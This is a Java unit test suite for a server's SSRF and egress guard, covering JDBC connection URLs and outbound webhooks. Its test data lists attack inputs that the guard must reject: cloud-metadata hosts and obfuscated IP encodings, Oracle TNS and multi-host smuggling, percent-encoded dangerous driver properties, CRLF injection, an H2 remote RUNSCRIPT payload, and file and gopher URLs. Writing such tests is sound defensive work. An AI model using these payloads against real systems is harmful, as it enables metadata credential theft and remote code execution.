package dev.sdg.server.security;

import com.sun.net.httpserver.HttpServer;
import dev.sdg.core.security.JdbcSecurityValidator;
import dev.sdg.server.SdgProperties;
import dev.sdg.server.storage.FilesystemArtifactStore;
import dev.sdg.server.storage.LoggingAuditStore;
import dev.sdg.server.webhooks.FilesystemWebhookStore;
import dev.sdg.server.webhooks.SdgDomainEvent;
import dev.sdg.server.webhooks.WebhookModels;
import dev.sdg.server.webhooks.WebhookModels.DeliveryStatus;
import dev.sdg.server.webhooks.WebhookModels.WebhookDeliveryView;
import dev.sdg.server.webhooks.WebhookModels.WebhookTestResult;
import dev.sdg.server.webhooks.WebhookModels.WebhookView;
import dev.sdg.server.webhooks.WebhookService;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicInteger;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Comprehensive SSRF and egress-bypass security verification across both JDBC connection URLs
 * ({@link JdbcSecurityValidator#validateJdbcUrl(String, boolean)} / {@link JdbcSecurityValidator#validateHost(String, boolean)})
 * and outbound webhook registration &amp; live HTTP delivery ({@link WebhookService}).
 */
class SsrfAndEgressGuardTest {

    @Test
    void blocksPrivateRfc1918CgnatLinkLocalLoopbackAndObfuscatedHostsInJdbcAndWebhooks(@TempDir Path tempDir)
            throws Exception {
        List<String> privateHosts = List.of(
                // RFC-1918 private networks
                "10.0.0.1",
                "172.16.5.4",
                "192.168.1.10",
                // RFC 6598 CGNAT & IPv4/IPv6 link-local & ULA
                "100.64.0.1",
                "169.254.1.1",
                "[fe80::1]",
                "[fc00::1]",
                "[fd12:3456::1]",
                // Unspecified / loopback / IP obfuscation tricks
                "0.0.0.0",
                "localhost",
                "db.localhost",
                "[::1]",
                "0x7f000001",
                "2130706433",
                "[::ffff:127.0.0.1]",
                // Local-network suffixes
                "internal-db.local",
                "service.corp.local."
        );

        WebhookService strictWebhooks = createWebhookService(tempDir, false);
        try {
            for (String host : privateHosts) {
                String jdbcUrl = "jdbc:postgresql://" + host + ":5432/app";
                assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl(jdbcUrl, false))
                        .as("JDBC URL targeting private/obfuscated host '%s' must be blocked when allowPrivate=false", host)
                        .isInstanceOf(SecurityException.class);

                String rawHost = host.startsWith("[") && host.endsWith("]")
                        ? host.substring(1, host.length() - 1)
                        : host;
                assertThatThrownBy(() -> JdbcSecurityValidator.validateHost(rawHost, false))
                        .as("Direct host validation for '%s' must fail when allowPrivate=false", rawHost)
                        .isInstanceOf(SecurityException.class);

                String webhookUrl = "https://" + host + "/sdg-webhook";
                assertThatThrownBy(() -> strictWebhooks.create(
                        "ssrf-guard", webhookUrl, List.of(WebhookModels.EVENT_RUN_COMPLETED), null, true))
                        .as("Webhook URL targeting private/obfuscated host '%s' must be blocked when allowPrivate=false", host)
                        .isInstanceOf(SecurityException.class);
            }

            // Public RFC 5737 TEST-NET-2 IP literal remains permitted under strict egress policy
            assertThatCode(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:postgresql://198.51.100.10:5432/app", false))
                    .doesNotThrowAnyException();
            WebhookView allowed = strictWebhooks.create(
                    "ssrf-guard", "https://198.51.100.10/sdg-webhook",
                    List.of(WebhookModels.EVENT_RUN_COMPLETED), null, false);
            assertThat(allowed.targetUrl()).isEqualTo("https://198.51.100.10/sdg-webhook");
        } finally {
            strictWebhooks.shutdown();
        }
    }

    @Test
    void unconditionallyBlocksCloudMetadataAndObfuscatedMetadataEvenWhenAllowPrivateIsTrue(@TempDir Path tempDir)
            throws Exception {
        List<String> cloudMetadataHosts = List.of(
                // AWS IMDSv1/v2, ECS task metadata, AWS DNS, AWS IPv6 IMDS
                "169.254.169.254",
                "169.254.170.2",
                "169.254.169.253",
                "[fd00:ec2::254]",
                // GCP & Azure metadata hostnames (including trailing-dot and mixed-case variants)
                "metadata.google.internal",
                "metadata.google.internal.",
                "METADATA.GOOGLE.INTERNAL",
                "metadata.goog",
                "metadata.azure.internal",
                "Metadata.Azure.Internal.",
                // IP obfuscation targeting 169.254.169.254 (hex, decimal, IPv4-mapped IPv6 dotted & hex)
                "0xa9fea9fe",
                "2852039166",
                "[::ffff:169.254.169.254]",
                "[::ffff:a9fe:a9fe]"
        );

        WebhookService permissiveWebhooks = createWebhookService(tempDir, true);
        try {
            for (String host : cloudMetadataHosts) {
                String jdbcUrl = "jdbc:postgresql://" + host + ":5432/app";
                assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl(jdbcUrl, false))
                        .as("Cloud metadata JDBC URL '%s' must be blocked when allowPrivate=false", jdbcUrl)
                        .isInstanceOf(SecurityException.class);
                assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl(jdbcUrl, true))
                        .as("Cloud metadata JDBC URL '%s' must ALWAYS be blocked even when allowPrivate=true", jdbcUrl)
                        .isInstanceOf(SecurityException.class);

                assertThatThrownBy(() -> JdbcSecurityValidator.validateHost(host, true))
                        .as("Direct validateHost('%s', true) must unconditionally block cloud metadata", host)
                        .isInstanceOf(SecurityException.class);

                String webhookUrl = "http://" + host + "/latest/meta-data/";
                assertThatThrownBy(() -> permissiveWebhooks.create(
                        "ssrf-meta", webhookUrl, List.of(WebhookModels.EVENT_RUN_COMPLETED), null, true))
                        .as("Cloud metadata webhook URL '%s' must ALWAYS be blocked even when allowPrivate=true", webhookUrl)
                        .isInstanceOf(SecurityException.class);
            }
        } finally {
            permissiveWebhooks.shutdown();
        }
    }

    @Test
    void blocksOracleTnsDescriptorSmugglingMultiHostBypassAndMultiPassPercentEncodedRceProperties() {
        // Oracle TNS descriptor smuggling to cloud metadata (blocked even when allowPrivate=true)
        List<String> alwaysBlockedJdbc = List.of(
                "jdbc:oracle:thin:@(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=169.254.169.254)(PORT=1521)))",
                "jdbc:oracle:thin:@(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=0xa9fea9fe)(PORT=1521)))",
                "jdbc:oracle:thin:@(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=metadata.google.internal)(PORT=1521)))",
                "jdbc:postgresql://198.51.100.10:5432,169.254.169.254:5432/app",
                // Multi-pass percent-encoded dangerous driver properties & metadata host smuggling
                "jdbc:mysql://198.51.100.10:3306/app?%61llowLoadLocalInfile=true",
                "jdbc:mysql://198.51.100.10:3306/app?%2561utoDeserialize=true",
                "jdbc:postgresql://198.51.100.10:5432/app?%252573ocketFactory=com.evil.Exploit",
                "jdbc:postgresql://%253169.254.169.254:5432/app",
                "jdbc:postgresql://198.51.100.10:5432/app?user=admin%0d%0aSet-Cookie:x=1",
                "jdbc:h2:mem:pwn;INIT=RUNSCRIPT FROM 'http://198.51.100.10/pwn.sql'"
        );
        for (String url : alwaysBlockedJdbc) {
            assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl(url, true))
                    .as("Smuggled/obfuscated JDBC URL must be blocked unconditionally: %s", url)
                    .isInstanceOf(SecurityException.class);
        }

        // Oracle TNS & multi-host smuggling to private RFC-1918 targets blocked when allowPrivate=false
        List<String> privateSmuggledJdbc = List.of(
                "jdbc:oracle:thin:@(DESCRIPTION=(ADDRESS=(PROTOCOL=TCP)(HOST=10.0.0.1)(PORT=1521)))",
                "jdbc:postgresql://198.51.100.10:5432,192.168.1.10:5432/app",
                "jdbc:sqlserver://172.16.5.4\\SQLEXPRESS;databaseName=app"
        );
        for (String url : privateSmuggledJdbc) {
            assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl(url, false))
                    .as("Private smuggled JDBC URL must be blocked when allowPrivate=false: %s", url)
                    .isInstanceOf(SecurityException.class);
        }
    }

    @Test
    void rejectsDisallowedWebhookSchemesAndEmbeddedCredentials(@TempDir Path tempDir) throws Exception {
        WebhookService webhooks = createWebhookService(tempDir, false);
        try {
            List<String> invalidUrls = List.of(
                    "file:///etc/passwd",
                    "gopher://198.51.100.10:70/_GET",
                    "ftp://198.51.100.10/export",
                    "https://user:secret@198.51.100.10/hook"
            );
            for (String url : invalidUrls) {
                assertThatThrownBy(() -> webhooks.create(
                        "ssrf-scheme", url, List.of(WebhookModels.EVENT_RUN_COMPLETED), null, true))
                        .as("Webhook URL '%s' with unsafe scheme or embedded credentials must be rejected", url)
                        .isInstanceOf(IllegalArgumentException.class);
            }
        } finally {
            webhooks.shutdown();
        }
    }

    @Test
    void blocksLiveHttpRedirectSsrfDuringWebhookDeliveryAndNeverHitsTrapEndpoint(@TempDir Path tempDir)
            throws Exception {
        AtomicInteger redirect302Hits = new AtomicInteger();
        AtomicInteger redirect307Hits = new AtomicInteger();
        AtomicInteger trapMetadataHits = new AtomicInteger();

        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        int port = server.getAddress().getPort();
        String trapUrl = "http://127.0.0.1:" + port + "/internal-metadata";

        server.createContext("/redirect-to-secret", ex -> {
            ex.getRequestBody().readAllBytes();
            redirect302Hits.incrementAndGet();
            ex.getResponseHeaders().set("Location", trapUrl);
            ex.sendResponseHeaders(302, -1);
            ex.close();
        });
        server.createContext("/redirect-307-to-secret", ex -> {
            ex.getRequestBody().readAllBytes();
            redirect307Hits.incrementAndGet();
            ex.getResponseHeaders().set("Location", trapUrl);
            ex.sendResponseHeaders(307, -1);
            ex.close();
        });
        server.createContext("/internal-metadata", ex -> {
            ex.getRequestBody().readAllBytes();
            trapMetadataHits.incrementAndGet();
            byte[] secretPayload = "{\"AccessKeyId\":\"TRAP-SHOULD-NEVER-BE-HIT\"}".getBytes(StandardCharsets.UTF_8);
            ex.getResponseHeaders().set("Content-Type", "application/json");
            ex.sendResponseHeaders(200, secretPayload.length);
            ex.getResponseBody().write(secretPayload);
            ex.close();
        });
        server.start();

        WebhookService service = createWebhookService(tempDir, true);
        try {
            // 1. Synchronous test ping against 302 redirect -> treated as failure, trap counter strictly 0
            WebhookView hook302 = service.create(
                    "redirect-ssrf",
                    "http://127.0.0.1:" + port + "/redirect-to-secret",
                    List.of(WebhookModels.EVENT_RUN_COMPLETED),
                    "redirect-test-secret-1234567890",
                    true
            );

            WebhookTestResult test302 = service.sendTest("redirect-ssrf", hook302.webhookId());
            assertThat(test302.delivered()).isFalse();
            assertThat(test302.statusCode()).isEqualTo(302);
            assertThat(test302.error()).isEqualTo("HTTP 302");
            assertThat(redirect302Hits.get()).isEqualTo(1);
            assertThat(trapMetadataHits.get())
                    .as("HttpClient.Redirect.NEVER must prevent following 302 redirects to /internal-metadata")
                    .isZero();

            // 2. Synchronous test ping against 307 Temporary Redirect (POST-preserving redirect) -> blocked too
            WebhookView hook307 = service.create(
                    "redirect-ssrf",
                    "http://127.0.0.1:" + port + "/redirect-307-to-secret",
                    List.of(WebhookModels.EVENT_RUN_FAILED),
                    "redirect-test-secret-0987654321",
                    true
            );

            WebhookTestResult test307 = service.sendTest("redirect-ssrf", hook307.webhookId());
            assertThat(test307.delivered()).isFalse();
            assertThat(test307.statusCode()).isEqualTo(307);
            assertThat(test307.error()).isEqualTo("HTTP 307");
            assertThat(redirect307Hits.get()).isEqualTo(1);
            assertThat(trapMetadataHits.get())
                    .as("HttpClient.Redirect.NEVER must prevent following 307 redirects to /internal-metadata")
                    .isZero();

            // 3. Asynchronous domain-event dispatch -> also treats 302 as non-2xx failure (RETRYING) and never follows redirect
            service.onDomainEvent(new SdgDomainEvent(
                    WebhookModels.EVENT_RUN_COMPLETED, "redirect-ssrf", Map.of("runId", "run-redirect-ssrf-1")));

            WebhookDeliveryView asyncDelivery = awaitDeliveryByEvent(
                    service, "redirect-ssrf", hook302.webhookId(), WebhookModels.EVENT_RUN_COMPLETED);
            assertThat(asyncDelivery.status()).isEqualTo(DeliveryStatus.RETRYING);
            assertThat(asyncDelivery.lastStatusCode()).isEqualTo(302);
            assertThat(asyncDelivery.lastError()).isEqualTo("HTTP 302");
            assertThat(redirect302Hits.get()).isEqualTo(2);
            assertThat(trapMetadataHits.get())
                    .as("Async webhook outbox dispatch must NEVER follow HTTP 302 redirect to /internal-metadata")
                    .isZero();
        } finally {
            service.shutdown();
            server.stop(0);
        }
    }

    private static WebhookDeliveryView awaitDeliveryByEvent(
            WebhookService service,
            String projectName,
            String webhookId,
            String eventType
    ) throws InterruptedException {
        long deadline = System.currentTimeMillis() + 5_000L;
        while (System.currentTimeMillis() < deadline) {
            List<WebhookDeliveryView> rows = service.listDeliveries(projectName, webhookId, 10);
            for (WebhookDeliveryView row : rows) {
                if (eventType.equals(row.eventType()) && row.attempts() >= 1) {
                    return row;
                }
            }
            Thread.sleep(25L);
        }
        throw new AssertionError("Timed out waiting for async delivery of event " + eventType
                + "; deliveries=" + service.listDeliveries(projectName, webhookId, 10));
    }

    private static WebhookService createWebhookService(Path tempDir, boolean allowPrivateHosts) throws Exception {
        SdgProperties props = new SdgProperties(
                "SDG SSRF Test",
                tempDir.resolve("workspaces").toString(),
                tempDir.resolve("drivers").toString(),
                tempDir.resolve("output").toString(),
                tempDir.resolve("runs").toString(),
                tempDir.resolve("examples").toString(),
                true,
                false,
                false,
                allowPrivateHosts,
                List.of("http://localhost:*"),
                4,
                120,
                "filesystem",
                null,
                new SdgProperties.AuthProperties("none", null),
                null
        );
        FilesystemArtifactStore artifactStore = new FilesystemArtifactStore(props);
        LoggingAuditStore auditStore = new LoggingAuditStore();
        AuthorizationService authz = new AuthorizationService(props, new InMemorySecurityRepository(), auditStore);
        FilesystemWebhookStore store = new FilesystemWebhookStore(artifactStore);
        return new WebhookService(store, authz, auditStore, props);
    }
}
